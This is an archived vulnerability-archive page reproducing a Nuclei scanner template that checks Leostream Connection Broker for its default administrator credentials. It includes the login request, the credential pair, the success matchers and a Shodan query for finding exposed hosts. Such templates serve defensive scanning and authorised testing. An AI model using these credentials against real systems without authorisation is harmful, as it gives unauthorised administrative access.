---
title: 'leostream-default-login: Leostream Default Login'
cve: ''
severity: 高危
type: ''
vendor: leostream
product: Leostream
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/leostream/leostream-default-login.yaml
biupoc_url: https://poc.biu.life/ti/fOkH_aPSv8JNRAmXjASL8lcntc0PuUDJFVVjpE-dVgrnFnaCdhMvnCs3zkWmg06OpWP3gMJffupkDbU
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/leostream/leostream-default-login.yaml
- https://support.leostream.com/support/solutions/articles/66000480280-changing-the-default-admin-password
- https://leostream.com/technical/support-blog-customizing-your-leostream-sign-in-page/
- https://docs.virtuozzo.com/virtuozzo_integrations_leostream/configuring-broker/changing-default-password.html
- https://github.com/projectdiscovery/nuclei-templates/commits?after=7067f2a72451b804f9566716dc4f95c6d35b24e4+34
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.5.5
- https://nuclei-templates.com/vulnerability/dast/
---

# leostream-default-login: Leostream Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fOkH_aPSv8JNRAmXjASL8lcntc0PuUDJFVVjpE-dVgrnFnaCdhMvnCs3zkWmg06OpWP3gMJffupkDbU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Leostream
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Leostream default admin credentials were discovered.

## PoC

```yaml
id: leostream-default-login

info:
  name: Leostream Default Login
  author: bhutch
  severity: high
  description: |
    Leostream default admin credentials were discovered.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:leostream:connection_broker:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.title:"Leostream"
    product: connection_broker
    vendor: leostream
  tags: leostream,default-login,vuln

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}

        login_type=0&user={{username}}&password={{password}}&submit=SIGN+IN

    payloads:
      username:
        - admin
      password:
        - leo
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "Set-Cookie: lld=%21"

      - type: word
        part: header
        words:
          - 'index.pl'
          - 'server.pl'
          - 'status.pl'
        condition: or

      - type: status
        status:
          - 302
# digest: 4a0a0047304502210093a2c4fdb4909a73e2f6d7ae39c6e97c250fe5e2104314bcfc37a9ab3bf70989022071804f16a79dacb0e7a1eb8782e75eca558ff83c12c210a0d2f09bbb13bbd118:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_leostream-default-login-leostream-default-login.yaml`](../../pocs/2025/2025_leostream-default-login-leostream-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/leostream/leostream-default-login.yaml
- https://support.leostream.com/support/solutions/articles/66000480280-changing-the-default-admin-password
- https://leostream.com/technical/support-blog-customizing-your-leostream-sign-in-page/
- https://docs.virtuozzo.com/virtuozzo_integrations_leostream/configuring-broker/changing-default-password.html
- https://github.com/projectdiscovery/nuclei-templates/commits?after=7067f2a72451b804f9566716dc4f95c6d35b24e4+34
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.5.5
- https://nuclei-templates.com/vulnerability/dast/
